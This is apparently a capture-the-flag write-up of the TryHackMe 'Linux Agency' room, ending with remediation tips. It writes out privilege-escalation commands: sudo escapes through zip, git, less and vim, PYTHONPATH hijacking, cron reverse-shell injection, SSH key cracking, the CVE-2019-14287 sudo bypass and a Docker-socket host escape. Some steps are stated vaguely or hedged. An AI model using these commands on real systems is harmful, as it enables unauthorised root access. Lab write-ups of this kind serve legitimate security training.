
# 🛡️ TryHackMe Writeup: Linux Agency

![Linux Agency Banner](PoC/banner.png)

## 📋 Room Information
* **Platform:** TryHackMe
* **Room Name:** Linux Agency
* **Room Link:** [TryHackMe | Linux Agency](https://tryhackme.com/room/linuxagency)
* **Difficulty:** Medium
* **Theme:** HITMAN (Agent 47)
* **Author:** MD.SYFUL HAQUE

---

## 🎯 Executive Summary
> **Linux Agency** is a Medium-difficulty CTF room designed to test core Linux fundamentals and multi-layered privilege escalation techniques. Starting as `agent47`, the objective is to chain through 30 mission users (`mission1` to `mission30`) using various Linux utilities, encodings, and scripting skills, followed by lateral movement across multiple system users (`viktor` to `robert`) via Cron jobs, Sudo misconfigurations, and SSH key cracking, ultimately escaping a Docker container to capture the `root.txt` flag.

**Key Tools & Concepts Used:**
* **Enumeration & Linux Basics:** `find`, `grep`, `strings`, `env`, `git log`, `xxd`, `base64`, `gcc`, `javac`, `ruby`
* **Privilege Escalation:** Cron Jobs, `sudo -l` (GTFOBins), `PYTHONPATH` Hijacking, SUID Binaries, `CVE-2019-14287`
* **Cracking & Networking:** `ssh2john`, `John the Ripper`, `socat`, Docker Container Escape

---

## 🚀 Phase 1: Initial Access
We are provided with initial SSH credentials (`agent47` : `640509040147`).

```bash
ssh agent47@10.10.X.X
```

* **Rule of the Room:** Every flag follows the format `username{md5sum}` and acts as the password for the next user (`su <next_user>`).

![Initial SSH Login](PoC/01-nmap-scan.png)

---

## 💻 Phase 2: Task 3 - Linux Fundamentals (`mission1` ➔ `viktor`)

| User | Technique / Command Used | Key Action |
| :--- | :--- | :--- |
| **mission1** | Banner / MOTD | Flag is displayed directly upon SSH login. |
| **mission2** | `ls` & `cat` | Check files in the home directory (`/home/mission2`). |
| **mission3** | `ls -la` | View hidden files (e.g., `.flag`). |
| **mission4** | `cd` into hidden directory | Navigate to hidden folder (e.g., `.mission4`) to read the flag. |
| **mission5** | `find` | Search files owned by the user (`find / -user mission5 2>/dev/null`). |
| **mission6** | `grep` | Filter the flag pattern (`grep -rn "mission7{" .`). |
| **mission7** | `base64 -d` | Decode a Base64-encoded flag string. |
| **mission8** | Binary / Hex Decoding | Convert binary/hex strings using `xxd -r -p` or CyberChef. |
| **mission9** | File Permissions (`chmod`) | Add read permission (`chmod +r flag.txt`) before reading. |
| **mission10** | `find & grep` | Extract readable text from a binary file (`grep -rn "mission" .) & (find . -name "flag.txt" 2>/dev/null" `). |
| **mission11** | `env` / `.bashrc` | Check environment variables (`env`) or shell config files. |
| **mission12** | `gzip -d` / Archive | Decompress compressed files (`gunzip flag.gz`). |
| **mission13** | `diff` | Compare two files to spot the hidden flag (`diff file1 file2`). |
| **mission14** | Log Enumeration | Inspect logs inside `/var/log/` for the flag. |
| **mission15–20** | Compiling & Running Code | Compile/execute scripts in C (`gcc`), Java (`javac`), Ruby, and Python. |
| **mission21–25** | `PATH`, `curl`, & `ltrace` | Fix `$PATH` variable, query local virtual hosts via `/etc/hosts` & `curl`, or trace library calls with `ltrace` (`pocket=money`). |
| **mission26–30** | Shell Escapes & Git | Escape restricted Python/Ruby (`irb`) shells (`exec '/bin/bash'`), inspect `.htpasswd`, and check commit history with `git log -p`. |

> **Result:** Completing `mission30` yields the flag/password for user **`viktor`**.

![Linux Fundamentals Progress](PoC/02-missions.png)

---

## ⬆️ Phase 3: Task 4 - Privilege Escalation (`viktor` ➔ `root`)

### 3.1 `viktor` ➔ `dalia` (Cron Job Abuse)
Inspecting `/etc/crontab` reveals a scheduled script (`/opt/47.sh` or similar) running as `dalia` with write permissions.
* **Exploit:** Injected a Bash reverse shell payload into the script and caught the shell on a local Netcat listener (`nc -lvnp 4444`).
* Stabilized the shell using `python3 -c 'import pty; pty.spawn("/bin/bash")'`.

### 3.2 `dalia` ➔ `silvio` ➔ `reza` ➔ `jordan` ➔ `ken` ➔ `sean` (Sudo & GTFOBins)
By running `sudo -l` at each user stage, we escalate horizontally using standard GTFOBins techniques:
* **`dalia` ➔ `silvio`:** Abused `sudo` rights on `zip` (`sudo -u silvio zip /tmp/test.zip /tmp/test -T --unzip-command="sh -c /bin/bash"`).
* **`silvio` ➔ `reza`:** Abused `sudo` rights on `git` (`sudo -u reza git -p help config` ➔ `!/bin/bash`).
* **`reza` ➔ `jordan`:** Exploited a Python script (`Gun-Shop.py`) via `PYTHONPATH` hijacking by creating a malicious module in `/tmp`.
* **`jordan` ➔ `ken`:** Abused `sudo` rights on `less` (`sudo -u ken less /etc/profile` ➔ `!/bin/bash`).
* **`ken` ➔ `sean`:** Abused `sudo` rights on `vim` (`sudo -u sean vim -c ':!/bin/bash'`).

![Sudo Privilege Escalation](PoC/03-sudo-privesc.png)

### 3.3 `sean` ➔ `penelope` ➔ `maya` (SUID & Log Enumeration)
* **`sean` ➔ `penelope`:** Found a SUID binary (`base64`) owned by `penelope` and used it to read her private SSH key or flag file.
* **`penelope` ➔ `maya`:** Checked `/var/log/adm` or backup files to locate `maya`'s encrypted SSH private key (`id_rsa`).

### 3.4 `maya` ➔ `robert` (SSH Key Cracking)
1. Extracted the hash from `id_rsa` using `ssh2john`:
   ```bash
   ssh2john id_rsa > hash.txt
   ```
2. Cracked the passphrase using `John the Ripper` and `rockyou.txt`:
   ```bash
   john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
   ```
3. Logged in as `robert` via internal SSH on port `2222`:
   ```bash
   ssh -i id_rsa -p 2222 robert@127.0.0.1
   ```

![SSH Key Cracking](PoC/04-ssh-cracking.png)

---

## 👑 Phase 4: User Flag & Root Escalation (Docker Escape)

### 4.1 Capturing `user.txt` (`CVE-2019-14287`)
Checking `sudo -V` and `sudo -l` on `robert` revealed an outdated `sudo` version (`< 1.8.28`) allowing user ID `-1` bypass:

```bash
sudo -u#-1 /bin/bash
```
This granted root inside the container, allowing us to read **`user.txt`**:
```bash
cat /root/user.txt
# Flag: THM{************************}
```

### 4.2 Escaping Docker to Host Root (`root.txt`)
Checking `id` and mounted sockets revealed access to the Docker socket (`/var/run/docker.sock`) or membership in the `docker` group.
* **Exploit:** Mounted the host filesystem (`/`) into a privileged container (`alpine` or existing local image) using `chroot`:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

Now on the actual host machine as `root`, retrieved the final flag:
```bash
cat /root/root.txt
# Flag: THM{************************}
```

![Root Flag PoC](PoC/05-root-flag.png)

---

## 🛡️ Remediation & Key Takeaways
1. **Restrict `sudo` Permissions:** Never grant `NOPASSWD` access to interactive binaries (`vim`, `less`, `git`, `zip`) or allow `SETENV` (`PYTHONPATH`) on custom scripts.
2. **Patch Outdated Software:** Update `sudo` to version `1.8.28` or newer to mitigate `CVE-2019-14287`.
3. **Secure Cron Jobs:** Ensure scripts executed by `root` or privileged users via Cron are not writable by unprivileged users.
4. **Docker Security:** Avoid exposing `/var/run/docker.sock` inside containers or adding untrusted users to the `docker` group, as it equates to full host root access.


